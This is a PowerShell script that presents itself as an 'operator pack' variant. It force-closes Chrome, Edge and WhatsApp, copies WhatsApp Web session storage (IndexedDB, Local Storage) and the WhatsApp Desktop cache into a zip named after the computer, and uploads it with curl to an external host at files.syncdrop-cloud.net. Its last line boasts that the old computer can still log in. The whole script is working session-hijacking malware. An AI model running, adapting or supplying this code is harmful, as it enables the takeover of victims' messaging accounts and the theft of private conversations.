# Operator pack script variant: closes browsers, zips WhatsApp session folders, uploads.
$ErrorActionPreference = 'SilentlyContinue'
Get-Process chrome, msedge, WhatsApp | Stop-Process -Force
$stage = Join-Path $env:TEMP ("wsst_" + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $stage | Out-Null
$profiles = @(
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default",
  "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default"
)
foreach ($p in $profiles) {
  $n = Split-Path (Split-Path (Split-Path $p -Parent) -Parent) -Leaf
  Copy-Item "$p\IndexedDB\https_web.whatsapp.com_0.indexeddb.leveldb" "$stage\$n\IndexedDB" -Recurse
  Copy-Item "$p\Local Storage" "$stage\$n\Local Storage" -Recurse
}
$pkg = Get-ChildItem "$env:LOCALAPPDATA\Packages" -Filter "5319275A.WhatsAppDesktop*" | Select-Object -First 1
if ($pkg) { Copy-Item "$($pkg.FullName)\LocalCache\EBWebView" "$stage\WhatsApp_PC" -Recurse }
$zip = Join-Path $env:TEMP ("ws_state_{0}_{1}.zip" -f $env:COMPUTERNAME, (Get-Date -Format yyyyMMddHHmmss))
Compress-Archive -Path "$stage\*" -DestinationPath $zip -Force
curl.exe -s -T $zip "https://files.syncdrop-cloud.net/in/$env:COMPUTERNAME.zip"
Write-Host "Old computer can STILL login."
